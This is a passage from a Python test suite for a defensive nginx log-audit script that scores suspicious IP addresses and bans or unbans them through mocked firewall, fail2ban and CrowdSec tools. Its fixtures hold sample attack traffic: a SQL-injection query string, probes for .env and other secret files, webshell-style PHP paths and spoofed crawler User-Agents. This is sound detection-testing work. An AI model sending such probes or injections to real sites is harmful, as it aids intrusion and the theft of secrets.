        self.assertIn('NGINX_LOG_AUDIT_UNBAN_SCOPE=manual relancer_action --unban "${EXP_LIFT[$i]}"', s)

    @unittest.skipUnless(os.geteuid() == 0, "--unban exige root")
    def test_274_rien_a_lever(self):
        rc, out, _ = self.run_cmd(["bash", self.prog, "--unban", self.IP, "--yes"])
        self.assertEqual(rc, 0, out)
        self.assertIn("Aucun bannissement trouvé pour " + self.IP + " (pare-feu manuel, jails fail2ban, liste CrowdSec)", out)



TC_RDAP = ('{"name": "TC-DATACENTER-LIMITED", "country": "HK", "port43": "whois.ripe.net",'
           ' "entities": [{"roles": ["registrant"], "vcardArray": ["vcard", [["fn", {}, "text", "Admin"]]]},'
           ' {"roles": ["abuse"], "vcardArray": ["vcard", [["email", {}, "text", "abuse@tcdatacenter.com"]]]}]}')
GOOGLEBOT = "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"


class DureeBannissementVpn(ChkNginxLogs):
    """2.185: a VPN, Tor or relay exit is shared by many people: BAN_DAYS_VPN (7 days), and the number of days asked on a terminal.
    Case of 85.203.15.130 (BigBlueButton, 2026-12-21): "VPN Consumer Frankfurt, Germany" was banned for 365 days (origin unknown)."""
    VPN, TOR = "11.203.15.130", "11.66.6.6"

    def setUp(self):
        super().setUp()
        self.mock("iptables", f'F={self.d}/rules; touch $F; o=$1; shift; case $o in -C) grep -qxF "$*" $F;; '
                              f'-I) echo "$*" >> $F;; -D) grep -vxF "$*" $F > $F.t; mv $F.t $F;; -S) sed "s/^/-A /" $F;; esac')
        rdap = ('{"name":"FRANKFURT-AM-MAIN-DE-11-203-15-0","country":"DE","entities":[{"roles":["registrant"],'
                '"vcardArray":["vcard",[["fn",{},"text","VPN Consumer Frankfurt, Germany"]]]}]}')
        tor = "\\n".join(["11.200.0.%d" % i for i in range(1, 12)] + [self.TOR])
        self.mock("curl", 'for a in "$@"; do case "$a" in\n'
                          f'  *rdap.org/ip/{self.VPN}) echo \'{rdap}\'; exit 0;;\n'
                          f'  *torbulkexitlist) printf "{tor}\\n"; exit 0;;\n'
                          'esac; done; exit 1')
        self.env["NGINX_TOOLS_IP_CACHE"] = self.path("cache-ip", "x")[:-2]
        self.env["NGINX_TOOLS_TOR_CACHE"] = os.path.join(self.d, "tor-exits.txt")
        self.env["NGINX_LOG_AUDIT_CRON_DIR"] = self.path("cron.d", "x")[:-2]
        os.makedirs(self.env["NGINX_LOG_AUDIT_CRON_DIR"], exist_ok=True)

    def echeance(self, ip):
        with open(os.path.join(self.env["NGINX_LOG_AUDIT_STATE_DIR"], "bans.tsv"), encoding="utf-8") as f:
            return [l.rstrip("\n").split("\t") for l in f if l.split("\t")[1:3] == ["banni", ip]][-1][5]

    @staticmethod
    def dans(jours):
        import datetime
        return (datetime.datetime.now() + datetime.timedelta(days=jours)).strftime("%Y-%m-%d")

    @unittest.skipUnless(os.geteuid() == 0, "--ban exige root")
    def test_vpn_et_tor_sept_jours_par_defaut(self):
        for ip, texte in ((self.VPN, "Provenance : VPN : VPN Consumer Frankfurt, Germany."), (self.TOR, "Provenance : sortie Tor.")):
            with self.subTest(ip=ip):
                self._preuves_sqli(ip)
                rc, out, err = self.run_cmd(["bash", self.prog, "--ban", ip, "--yes"])
                self.assertEqual(rc, 0, out + err)
                self.assertIn("(7 jours, BAN_DAYS_VPN)", out)
                self.assertIn(texte, out)
                self.assertNotIn("Durée du bannissement en jours", out)          # --yes: no question
                self.assertTrue(self.echeance(ip).startswith(self.dans(7)))

    @unittest.skipUnless(os.geteuid() == 0, "--ban exige root")
    def test_ban_days_vpn_option(self):
        self._preuves_sqli(self.VPN)
        rc, out, err = self.run_cmd(["bash", self.prog, "--ban", self.VPN, "--yes", "--ban-days-vpn", "2"])
        self.assertEqual(rc, 0, out + err)
        self.assertTrue(self.echeance(self.VPN).startswith(self.dans(2)))
        rc, _, err = self.run_cmd(["bash", self.prog, "--ban", self.VPN, "--yes", "--ban-days-vpn", "x"])
        self.assertNotEqual(rc, 0)
        self.assertIn("--ban-days-vpn attend un nombre de jours", err)

    def test_enquete_annonce_la_duree_vpn(self):
        self._preuves_sqli(self.VPN)
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", self.VPN, "--no-prompt"])
        self.assertIn("durée : 7 jours (BAN_DAYS_VPN) ; VPN : VPN Consumer Frankfurt, Germany", out)

    @unittest.skipUnless(os.geteuid() == 0, "--ban exige root")
    def test_nombre_de_jours_demande_dans_un_terminal(self):
        """The default is on the line (readline): Ctrl-U clears it. An invalid number is asked again; Enter keeps the default; 0 = no expiry."""
        self._preuves_sqli(self.VPN)
        question = b"en jours (Entr"
        for reponses, attendu in (([(question, b"\x153\n", 0.3)], self.dans(3)),
                                  ([(question, b"\x15abc\n", 0.3), (b"est attendu.", b"\x1512\n", 0.3)], self.dans(12)),
                                  ([(question, b"\n", 0.3)], self.dans(7)),
                                  ([(question, b"\x150\n", 0.3)], "jamais")):
            with self.subTest(attendu=attendu):
                if os.path.exists(os.path.join(self.d, "rules")):
                    os.remove(os.path.join(self.d, "rules"))
                texte, envoyees = self.run_pty(["bash", self.prog, "--ban", self.VPN],
                                               [(b"Confirmer le bannissement", b"o\n", 0.3)] + reponses + [(b"Justification du bannissement", b"\n", 0.3)])
                self.assertEqual(envoyees, 2 + len(reponses), texte[-1500:])
                self.assertIn("Règle iptables ajoutée", texte)
                self.assertTrue(self.echeance(self.VPN).startswith(attendu), self.echeance(self.VPN))

    @unittest.skipUnless(os.geteuid() == 0, "--ban exige root")
    def test_ban_days_donne_pas_de_question(self):
        self._preuves_sqli(self.VPN)
        texte, _ = self.run_pty(["bash", self.prog, "--ban", self.VPN, "--ban-days", "4"],
                                [(b"Confirmer le bannissement", b"o\n", 0.3), (b"Justification du bannissement", b"\n", 0.3)])
        self.assertNotIn("Durée du bannissement en jours", texte)
        self.assertTrue(self.echeance(self.VPN).startswith(self.dans(4)))


class ChkNginxLogs278(ChkNginxLogs):
    """2.75 à 2.78 : type d'adresse (VPN, Tor, hébergeur, apps/_vpn.py), nom du réseau quand l'organisation RDAP ne dit rien (« Admin »), verdict et
    recommandation de --investigate, plusieurs adresses avec synthèse."""

    def setUp(self):
        super().setUp()
        d = self.d
        self.mock("iptables", f'F={d}/rules; touch $F; o=$1; shift; case $o in -C) grep -qxF "$*" $F;; '
                              f'-I) echo "$*" >> $F;; -D) grep -vxF "$*" $F > $F.t; mv $F.t $F;; -S) sed "s/^/-A /" $F;; esac')
        tor = "\\n".join(["11.200.0.%d" % i for i in range(1, 12)] + ["11.66.6.6"])
        self.mock("curl", 'for a in "$@"; do case "$a" in\n'
                          f'  *rdap.org/ip/11.138.12.41) echo \'{TC_RDAP}\'; exit 0;;\n'
                          f'  *torbulkexitlist) printf "{tor}\\n"; exit 0;;\n'
                          'esac; done; exit 1')
        self.env["NGINX_TOOLS_IP_CACHE"] = self.path("cache-ip", "x")[:-2]
        self.env["NGINX_TOOLS_TOR_CACHE"] = os.path.join(d, "tor-exits.txt")
        self.bots = os.path.join(d, "bot_blocker.conf")
        with open(self.bots, "w") as f:
            f.write("map $http_user_agent $is_bad_bot {\n    ~*(AhrefsBot|webzio) 1;\n}\n")
        self.env["NGINX_TOOLS_BOT_BLOCKER"] = self.bots
        self.env["NGINX_LOG_AUDIT_CRON_DIR"] = self.path("cron.d", "x")[:-2]
        os.makedirs(self.env["NGINX_LOG_AUDIT_CRON_DIR"], exist_ok=True)

    def enquete(self, *ips):
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--investigate", *ips, "--no-prompt"])
        self.assertEqual(rc, 0, out + err)
        return out

    def test_278_faux_googlebot_catch_all_hebergeur_bannir(self):
        """Le cas de 45.138.12.41 : faux Googlebot, 58 requêtes au capteur, réseau TC-DATACENTER-LIMITED (organisation « Admin »)."""
        with open(os.path.join(self.logs, "odoo-catchall-444.log"), "w") as f:
            f.writelines(catchall("11.138.12.41", "31/Oct/2026", p) for p in ("/register", "/contact", "/forgot-password") * 20)
        self.add(acc("11.138.12.41", "31/Oct/2026", "23:31:00", "/", 301, GOOGLEBOT))
        out = self.enquete("11.138.12.41")
        self.assertIn("Propriétaire du bloc d'adresses : TC-DATACENTER-LIMITED (nom du réseau ; organisation RDAP « Admin », sans information", out)
        self.assertIn("Serveur loué chez un hébergeur : TC-DATACENTER-LIMITED", out)
        self.assertIn("Type d'adresse : hébergeur (TC-DATACENTER-LIMITED)", out)
        self.assertIn("Verdict : BANNIR", out)
        self.assertIn("durée : 30 jours (BAN_DAYS_HOSTING) ; hébergeur : TC-DATACENTER-LIMITED", out)
        self.assertIn("Commande : nginx-log-audit.sh --ban 11.138.12.41", out)
        self.assertIn("Score 3/7 : bannissement recommandé.", out)       # the --ban gate still finds its line

    def test_278_robot_qui_se_nomme_banni_lever_puis_bot_blocker(self):
        ua = "Mozilla/5.0 (X11; Linux x86_64) Chrome/120.0 Safari/537.36 (widget_v1/1.0)"
        self.add(*(acc("11.54.244.135", "01/Oct/2026", f"19:34:3{k}", p, 404, ua) for k, p in enumerate(("/careers", "/jobs", "/join-us", "/en_CA/careers"))))
        with open(os.path.join(self.d, "rules"), "w") as f:
            f.write("INPUT -s 11.54.244.135 -j DROP\n")
        out = self.enquete("11.54.244.135")
        self.assertIn("Verdict : LEVER LE BANNISSEMENT", out)
        self.assertIn("il se nomme dans son User-Agent : widget_v1", out)
        self.assertIn("ajouter widget_v1 à nginx/conf.d/bot_blocker.conf", out)
        self.assertIn("nature probable : robot d'offres d'emploi", out)
        self.assertIn("Commande : nginx-log-audit.sh --unban 11.54.244.135", out)

    def test_279_robot_qui_se_nomme_enumere_les_filtres_refuse_par_son_nom(self):
        # 2.163: filter enumeration alone by a robot that names itself: refused by its name, not banned by its address
        ua = "Mozilla/5.0 (compatible; crawlbot_v1/1.0; +https://crawl.example.test/bot)"
        self.add(*(acc("11.77.88.9", "10/Nov/2026", f"10:{k // 60:02d}:{k % 60:02d}",
                       f"/blog/presentations-3/tag/t{k}-7,x{k}-40", 200, ua) for k in range(70)))
        out = self.enquete("11.77.88.9")
        self.assertIn("Verdict : REFUSER LE ROBOT PAR SON NOM", out)
        self.assertIn("ajouter crawlbot_v1 à nginx/conf.d/bot_blocker.conf", out)
        self.assertNotIn("Verdict : BANIR", out)

    def test_278_robot_deja_refuse_et_robot_libre_non_banni(self):
        self.add(acc("11.66.33.79", "27/Sep/2026", "19:48:00", "/rss", 403, "webzio (+https://webz.io/bot.html)"),
                 acc("11.66.33.79", "27/Sep/2026", "19:48:01", "/feed", 200, "FeedSniffer/2.0"))
        out = self.enquete("11.66.33.79")
        self.assertIn("Verdict : REFUSER LE ROBOT PAR SON NOM", out)
        self.assertIn("déjà refusé par son nom dans bot_blocker.conf : webzio", out)
        self.assertIn("ajouter FeedSniffer à nginx/conf.d/bot_blocker.conf", out)
        self.assertIn("nature probable : découverte de flux RSS", out)

    def test_278_moteur_verifie_ne_pas_bannir(self):
        self.add(acc("66.249.66.1", "27/Sep/2026", "10:00:00", "/", 200, GOOGLEBOT))
        out = self.enquete("66.249.66.1")
        self.assertIn("Verdict : NE PAS BANNIR", out)
        self.assertIn("moteur de recherche vérifié", out)

    def test_278_sortie_tor_reconnue(self):
        self.add(acc("11.66.6.6", "27/Sep/2026", "10:00:00", "/", 200))
        out = self.enquete("11.66.6.6")
        self.assertRegex(out, r"Type d'adresse : sortie Tor \(liste officielle du projet Tor du \d{4}-\d\d-\d\d \d\d:\d\d\)")
        self.assertIn("sortie Tor : partagée par de nombreux utilisateurs", out)
        self.assertIn("11.66.6.6", open(self.env["NGINX_TOOLS_TOR_CACHE"]).read())

    def test_278_plusieurs_adresses_et_synthese(self):
        with open(os.path.join(self.logs, "odoo-catchall-444.log"), "w") as f:
            f.writelines(catchall("11.138.12.41", "31/Oct/2026", "/register") for _ in range(10))
        self.add(acc("11.138.12.41", "31/Oct/2026", "23:31:00", "/", 301, GOOGLEBOT), acc("11.9.8.7", "31/Oct/2026", "10:00:00", "/", 200))
        out = self.enquete("11.138.12.41", "11.9.8.7")
        synthese = out[out.index("SYNTHÈSE DES 2 ADRESSES ENQUÊTÉES"):]
        self.assertRegex(synthese, r"11\.138\.12\.41\s+BANNIR")
        self.assertRegex(synthese, r"11\.9\.8\.7\s+AUCUNE ACTION")
        self.assertIn("  nginx-log-audit.sh --ban 11.138.12.41", synthese)
        self.assertEqual(out.count("ANALYSE ET RECOMMANDATION"), 2)
        out2 = self.enquete("11.138.12.41,11.9.8.7")
        self.assertIn("SYNTHÈSE DES 2 ADRESSES ENQUÊTÉES", out2)

    def test_278_vpn_module_partage(self):
        import importlib.util
        spec = importlib.util.spec_from_file_location("_vpn", os.path.join(os.path.dirname(self.prog), "apps", "_vpn.py"))
        v = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(v)
        self.assertEqual(v.owner_label("Admin", "TC-DATACENTER-LIMITED"), "TC-DATACENTER-LIMITED")
        self.assertEqual(v.owner_label("Vultr Holdings, LLC", "NET-1"), "Vultr Holdings, LLC")
        self.assertEqual(v.kind_of("Tefincom S.A.", "NORDVPN"), ("VPN", "NordVPN"))
        self.assertEqual(v.kind_of("Admin", "TC-DATACENTER-LIMITED"), ("Hosting", "TC-DATACENTE"))
        self.assertIsNone(v.kind_of("Bell Canada", "BELL-NET"))
        cache = os.path.join(self.d, "tor-unit.txt")
        with open(cache, "w") as f:
            f.write("1.2.3.4\n")
        from unittest import mock
        with mock.patch.dict(os.environ, {"PATH": self.env["PATH"]}):     # the fake curl of this test
            os.utime(cache, (0, 0))                                      # too old: refresh tried; curl gives the list
            exits, date = v.tor_exits(cache)
            self.assertIn("11.66.6.6", exits)
            self.mock_exit("curl", 1)
            os.utime(cache, (0, 0))
            exits, _ = v.tor_exits(cache)                                 # download fails: the previous list is kept
            self.assertIn("11.66.6.6", exits)



AZURE_RDAP = ('{"name": "cloud", "country": "US", "port43": "whois.ripe.net",'
              ' "entities": [{"roles": ["registrant"], "vcardArray": ["vcard", [["fn", {}, "text", "Divya Quamara"]]]},'
              ' {"roles": ["abuse"], "vcardArray": ["vcard", [["email", {}, "text", "abuse@microsoft.com"]]]}]}')


class ChkNginxLogs279(ChkNginxLogs278):
    """2.79 : l'enquête compte aussi les requêtes REFUSÉES par nginx (blocked-probes.log) ; la ligne RÉSUMÉ donne le nombre de bannissements fail2ban."""

    def setUp(self):
        super().setUp()
        tor = "\\n".join("11.200.0.%d" % i for i in range(1, 12))
        self.mock("curl", 'for a in "$@"; do case "$a" in\n'
                          f'  *rdap.org/ip/11.196.59.85) echo \'{AZURE_RDAP}\'; exit 0;;\n'
                          f'  *torbulkexitlist) printf "{tor}\\n"; exit 0;;\n'
                          'esac; done; exit 1')

    def test_279_sondes_refusees_comptent_dans_l_enquete(self):
        ip = "11.196.59.85"
        self.add(acc(ip, "30/Oct/2026", "03:00:00", "/md5.php3", 404, "-"), acc(ip, "30/Oct/2026", "03:00:01", "/en_CA/md5.php3", 303, "-"))
        pages = ["/this_is_a_new_hello_world.php", "/wp-content/plugins/hellopress/wp_filemanager.php", "/3PJcpMFsD8B.php", "/ab.php"] * 7
        with open(os.path.join(self.logs, "blocked-probes.log"), "w") as f:
            f.writelines(f'{ip} - - [01/Nov/2026:04:{i // 60:02d}:{i % 60:02d} -0400] "GET {p} HTTP/1.1" 404 146 "-" "-" host="www.exemple.org"\n'
                         for i, p in enumerate(pages))
        resume = os.path.join(self.d, "resume.txt")
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt"], env_extra={"INV_RESUME_FILE": resume})
        self.assertEqual(rc, 0, out + err)
        self.assertIn("30 requêtes dans tout l'historique disponible, dont 28 refusées par nginx (blocked-probes.log)", out)
        self.assertRegex(out, r"\[✓\] Recherche de fichiers sensibles : \d+ requêtes")
        self.assertIn("Type d'adresse : hébergeur (Microsoft)", out)            # 1.1 of apps/_vpn.py: the abuse mailbox is read too
        self.assertIn("Score 3/7 : bannissement recommandé.", out)              # the --ban gate accepts it now
        self.assertIn("Verdict : BANNIR", out)
        ligne = open(resume, encoding="utf-8").read().strip()
        self.assertTrue(ligne.startswith(f"RÉSUMÉ|{ip}|BANNIR|"), ligne)
        champs = ligne.split("|")
        self.assertEqual(champs[4], "0")                                        # fifth field: fail2ban bans (none here)
        self.assertEqual(champs[5], "3")                                        # 2.85: sixth field: score of the investigation

    def test_299_scanner_cache_php_et_user_agent_ecorche(self):
        """2.99 : 167.172.73.52 (2026-11-20) : 5 sondes //images/images/cache.php refusées par nginx, User-Agent « Mozlila ... Bulid ... Moblie ».
        Avant : 0 fichier sensible, « il se nomme dans son User-Agent : Mozlila », score 1/7 et verdict LEVER LE BANNISSEMENT."""
        ip = "11.196.59.85"
        ua = ("Mozlila/5.0 (Linux; Android 7.0; SM-G892A Bulid/NRD90M; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 "
              "Chrome/60.0.3112.107 Moblie Safari/537.36")
        pages = ["//cgi-bin/cgi-bin/cgi-bin/cgi-bin/cache.php", "//images/images/cache.php", "//images/images/images/images/images/images/cache.php",
                 "//images/images/images/images/images/images/images/cache.php", "//images/images/images/images/images/images/images/images/cache.php"]
        with open(os.path.join(self.logs, "blocked-probes.log"), "w") as f:
            f.writelines(f'{ip} - - [20/Nov/2026:00:00:{33 + i:02d} -0500] "GET {p} HTTP/1.1" 404 146 "-" "{ua}" host="www.exemple.org"\n'
                         for i, p in enumerate(pages))
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt"])
        self.assertEqual(rc, 0, out + err)
        self.assertRegex(out, r"\[✓\] Recherche de fichiers sensibles : 5 requêtes")
        self.assertIn("[✓] Refusées par les règles de sécurité de nginx : 5 requêtes", out)
        self.assertIn("[✓] User-Agent de navigateur falsifié : 5 requêtes, fautes de frappe Mozlila, Bulid, Moblie", out)
        self.assertNotIn("il se nomme dans son User-Agent", out)
        self.assertNotIn("LEVER LE BANNISSEMENT", out)
        self.assertIn("Score 3/7 : bannissement recommandé.", out)
        self.assertIn("Verdict : BANNIR", out)

    def test_299_navigateurs_reels_sans_faute(self):
        """Les User-Agents de vrais navigateurs ne sont jamais vus comme falsifiés ; une page Odoo ordinaire n'est pas un script serveur."""
        ip = "11.196.59.85"
        uas = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:160.0) Gecko/20100101 Firefox/160.0",
               "Mozilla/5.0 (Linux; Android 14; SM-S918B Build/UP1A.231005.007) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Mobile Safari/537.36",
               "Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Mobile/15E148 Safari/604.1"]
        for i, ua in enumerate(uas * 2):
            self.add(acc(ip, "20/Nov/2026", f"10:00:{i:02d}", "/event", 200, ua))
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt"])
        self.assertEqual(rc, 0, out + err)
        self.assertNotIn("falsifié", out)
        self.assertIn("Recherche de fichiers sensibles : 0 requêtes", out)
        self.assertIn("Refusées par les règles de sécurité de nginx : 0 requêtes", out)


class ChkNginxLogs282(ChkNginxLogs274):
    """2.82 : une adresse bloquée SEULEMENT par la liste CrowdSec n'a pas de levée recommandée sur la seule foi de l'absence de trace locale ; si un
    bannissement manuel s'y ajoute, la recommandation prévient que la levée retire aussi la liste CrowdSec."""

    def test_282_crowdsec_seul_pas_de_levee_recommandee(self):
        with open(os.path.join(self.d, "ipset"), "w") as f:
            f.write(f"crowdsec-blocklist-v4 {self.IP}\n")
        resume = os.path.join(self.d, "resume.txt")
        rc, out, err = self.run_cmd(["bash", self.prog, "--investigate", self.IP, "--no-prompt"], env_extra={"INV_RESUME_FILE": resume})
        self.assertEqual(rc, 0, out + err)
        self.assertIn("Verdict : LAISSER À CROWDSEC", out)
        self.assertNotIn("Verdict : LEVER", out)
        self.assertNotIn("Commande : nginx-log-audit.sh --unban", out)
        self.assertIn("exception PERMANENTE", out)
        self.assertTrue(open(resume, encoding="utf-8").read().strip().startswith(f"RÉSUMÉ|{self.IP}|LAISSER À CROWDSEC|"))

    def test_282_pare_feu_et_crowdsec_la_levee_previent(self):
        with open(os.path.join(self.d, "rules"), "w") as f:
            f.write(f"INPUT -s {self.IP} -j DROP\n")
        with open(os.path.join(self.d, "ipset"), "w") as f:
            f.write(f"crowdsec-blocklist-v4 {self.IP}\n")
        rc, out, err = self.run_cmd(["bash", self.prog, "--investigate", self.IP, "--no-prompt"])
        self.assertEqual(rc, 0, out + err)
        self.assertIn("Verdict : LEVER LE BANNISSEMENT", out)
        self.assertIn("Commande : nginx-log-audit.sh --unban " + self.IP, out)
        self.assertIn("lève AUSSI la liste CrowdSec", out)


class ChkNginxLogs285(ChkNginxLogs282):
    """2.85 : --unban-recommended et --unban-check donnent le verdict de --investigate (une seule logique) ; le score est le 6e champ du RÉSUMÉ ;
    une injection SQL garde un bannissement dans --investigate comme ailleurs."""

    def _banni(self, ip):
        self.mock("iptables", f'F={self.d}/rules; touch $F; o=$1; shift\ncase $o in\n -S) echo "-P INPUT ACCEPT"; '
                              f'sed -E "s#^INPUT -s ([^ ]+) -j DROP\\$#-A INPUT -s \\1/32 -j DROP#" $F;;\n -C) grep -qxF "$*" $F;; -I) echo "$*" >> $F;; '
                              f'-D) grep -qxF "$*" $F || exit 1; grep -vxF "$*" $F > $F.t; mv $F.t $F;;\nesac')
        with open(os.path.join(self.d, "rules"), "a") as f:
            f.write(f"INPUT -s {ip} -j DROP\n")

    def test_285_le_resume_porte_le_score(self):
        ip = "11.89.160.90"
        self.add(*(acc(ip, "25/Sep/2026", f"08:00:0{k}", f"/page-{k}", 200, "Mozilla/5.0 (X11; Linux x86_64) Firefox/120.0") for k in range(3)))
        resume = os.path.join(self.d, "resume285.txt")
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt"], env_extra={"INV_RESUME_FILE": resume})
        self.assertEqual(rc, 0, out + err)
        champs = open(resume, encoding="utf-8").read().strip().split("|")
        self.assertEqual(champs[1], ip)
        self.assertRegex(champs[5], r"^\d$", champs)                  # RÉSUMÉ|ip|verdict|reason|f2b_bans|score
        self.assertEqual(len(champs), 6)

    def test_285_injection_sql_garde_le_bannissement_dans_investigate(self):
        ip = "11.89.160.91"
        self._banni(ip)
        self.add(acc(ip, "25/Sep/2026", "08:00:00", "/shop/x?order=website_sequence%20asc%27%20UNION%20ALL%20SELECT%20%27ndwcjm", 200, "Mozilla/5.0 (X11; Linux x86_64) Firefox/120.0"))
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt"])
        self.assertEqual(rc, 0, out + err)
        self.assertIn("Verdict : GARDER LE BANNISSEMENT", out)
        self.assertIn("1 requêtes d'injection SQL", out)      # reason of the verdict (was "injection SQL dans les journaux")
        self.assertNotIn("Verdict : LEVER", out)

    @unittest.skipUnless(os.geteuid() == 0, "--unban-recommended exige root")
    def test_285_low_score_et_investigate_disent_la_meme_chose(self):
        """The case of 2026-11-03: --unban-recommended said 0/7 (lift) where --investigate said 3/7 (BANNIR). Same verdict and same score now."""
        ip = "11.89.160.92"
        self.add(*(acc(ip, "03/Nov/2026", "09:49:3" + str(k % 10), p, 404, CHROME) for k, p in enumerate(
            ["/.env", "/.env.production", "/.gitlab-ci.yml", "/backend/.env", "/deploy.sh", "/wp-login.php", "/WEB-INF/web.xml", "/", "/", "/x"])))
        self.mock("fail2ban-client", f'case "$1 $2" in "ping ") exit 0;; "status ") echo \'`- Jail list:\tjail-a\';; '
                                     f'"status jail-a") echo "|- Banned IP list:\t{ip}";; *) exit 0;; esac')
        _, inv, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt"])
        verdict = re.search(r"Verdict : (.+)", inv).group(1).strip()
        score = re.search(r"Score (\d)/7", inv).group(1)
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--unban-recommended", "--no-prompt", "--yes"])
        self.assertEqual(rc, 0, err)
        self.assertRegex(out, r"\s" + re.escape(ip) + r"\s+" + score + r"/7\s+" + re.escape(verdict) + r"\s")
        self.assertNotIn("levée (jail", out, "an address that --investigate keeps is never lifted")

class ChkNginxLogs2174(EnvTest):
    """2.174: the score, the verdict and the clues that fired are coloured, in the live output and in a report captured or read from the cache."""
    M, R, Y, G, B, E = "<M>", "<R>", "<Y>", "<G>", "<B>", "<E>"

    def colorer(self, texte, couleurs=True, mode=""):
        with open(os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "nginx-log-audit.sh"), encoding="utf-8") as f:
            src = f.read()
        fonctions = src[src.index("couleur_score() {"):src.index("\nindice() {")]
        noms = {"C_MAL": self.M, "C_RED": self.R, "C_YELLOW": self.Y, "C_GREEN": self.G, "C_BOLD": self.B, "C_RESET": self.E}
        env = dict(os.environ, BAN_THRESHOLD="3", SENSITIVE_RE=r"/\.env", **{k: v if couleurs else "" for k, v in noms.items()})
        r = subprocess.run(["bash", "-c", fonctions + f"\ncolorer_enquete {mode}"], input=texte, capture_output=True, text=True, env=env, timeout=30)
        self.assertEqual((r.returncode, r.stderr), (0, ""))
        return r.stdout

    def test_2174_elements_importants(self):
        cas = [
            ("         → Score 3/7 : bannissement recommandé.", "         <M>→ Score 3/7 : bannissement recommandé.<E>"),
            ("      → Score 2/7 (seuil de proposition : 3) : à surveiller", "      → Score <Y>2/7<E> (seuil de proposition : 3) : à surveiller"),
            ("      → Score 0/7 (seuil de proposition : 3)", "      → Score <G>0/7<E> (seuil de proposition : 3)"),
            ("      → Score 3/7 : IP protégée (équipe)", "      <G>→ Score 3/7 : IP protégée (équipe)<E>"),
            ("      [✓] Rafale : 69 pages", "      <Y>[✓] Rafale : 69 pages<E>"),
            ("      [✓] Taux d'erreurs élevé : 858/876", "      <R>[✓] Taux d'erreurs élevé : 858/876<E>"),
            ("      [ ] Double identité : non", "      [ ] Double identité : non"),
            ("      Signes d'hostilité : 3 (x)", "      Signes d'hostilité : <M>3<E> (x)"),
            ("      Signes d'hostilité : 0 (aucun)", "      Signes d'hostilité : <G>0<E> (aucun)"),
            ("      Signes d'automatisation : 1 (x)", "      Signes d'automatisation : <Y>1<E> (x)"),
            ("  Verdict : BANNIR", "  Verdict : <M>BANNIR<E>"),
            ("  Verdict : LAISSER À FAIL2BAN", "  Verdict : <Y>LAISSER À FAIL2BAN<E>"),
            ("  Verdict : LEVER LE BANNISSEMENT", "  Verdict : <G>LEVER LE BANNISSEMENT<E>"),
            ("      verdict : BANNIR, score 3/7", "      verdict : <M>BANNIR<E>, score <M>3/7<E>"),
            ("      verdict : aucun, score ?/7", "      verdict : <B>aucun<E>, score <B>?/7<E>"),
            ("  Commande : nginx-log-audit.sh --ban 203.0.113.5", "  Commande : <B>nginx-log-audit.sh --ban 203.0.113.5<E>"),
            ("      j : 660 détections, 1 bannissements (2026-12-19)", "      j : 660 détections, <M>1<E> bannissements (2026-12-19)"),
            ("      j : 2 détections, 0 bannissements (2026-12-19)", "      j : 2 détections, 0 bannissements (2026-12-19)"),
            ("      Codes HTTP : 18x302, 858x403", "      Codes HTTP : 18x302, <M>858x403<E>"),
            ("        6x /www/.env", "        6x <M>/www/.env<E>"),
            ("        6x /events", "        6x /events"),
            ("  \033[1mdéjà en couleur : Score 3/7\033[0m", "  \033[1mdéjà en couleur : Score 3/7\033[0m"),
        ]
        self.assertEqual(self.colorer("\n".join(c[0] for c in cas) + "\n").splitlines(), [c[1] for c in cas])
        self.assertEqual(self.colorer("      6x /backup.sql (403) [site]\n", mode="all"), "      6x <M>/backup.sql (403) [site]<E>\n")

    def test_2174_sortie_redirigee_inchangee(self):
        texte = "  Verdict : BANNIR\n      → Score 3/7 : bannissement recommandé.\n"
        self.assertEqual(self.colorer(texte, couleurs=False), texte)


class ChkNginxLogs2174Complet(ChkNginxLogs):
    def test_2174_le_texte_est_le_meme_avec_et_sans_couleur(self):
        ip = "203.0.113.66"
        self.add(*(acc(ip, "19/Dec/2026", f"08:05:{50 + k // 20}", f"/d{k}/.env", 403) for k in range(60)))
        cmd = ["bash", self.prog, "prod", "--investigate", ip, "--no-prompt"]
        rc, brut, err = self.run_cmd(cmd)
        self.assertEqual(rc, 0, brut + err)
        self.assertNotIn("\033", brut)
        self.env["REPORT_ERR_COULEUR"] = "1"
        r = subprocess.run(cmd, capture_output=True, text=True, env=self.env, stdin=subprocess.DEVNULL, timeout=120, check=False)      # run_cmd removes the colours
        rc, couleur, err = r.returncode, r.stdout, r.stderr
        self.assertEqual(rc, 0, couleur + err)
        self.assertEqual(re.sub(r"\033\[[0-9;]*m", "", couleur), brut)
        self.assertRegex(couleur, r"\033\[[0-9;]*m→ Score [3-7]/7 : bannissement recommandé")
        self.assertRegex(couleur, r"\033\[[0-9;]*m\[✓\] Recherche de fichiers sensibles")
        self.assertRegex(couleur, r"Commande : \033\[")


for _classe in (ChkNginxLogs272, ChkNginxLogs273, ChkNginxLogs274, DureeBannissementVpn, ChkNginxLogs278, ChkNginxLogs279, ChkNginxLogs282, ChkNginxLogs285, ChkNginxLogs2174Complet):
    for _nom in [n for n in vars(ChkNginxLogs) if n.startswith("test")]:
        setattr(_classe, _nom, None)                                      # same fixtures as ChkNginxLogs, without running its tests twice
for _nom in [n for n in vars(ChkNginxLogs278) if n.startswith("test")]:
    setattr(ChkNginxLogs279, _nom, None)
for _nom in [n for n in vars(ChkNginxLogs274) if n.startswith("test")]:
    setattr(ChkNginxLogs282, _nom, None)
for _nom in [n for n in vars(ChkNginxLogs282) if n.startswith("test")]:
    setattr(ChkNginxLogs285, _nom, None)
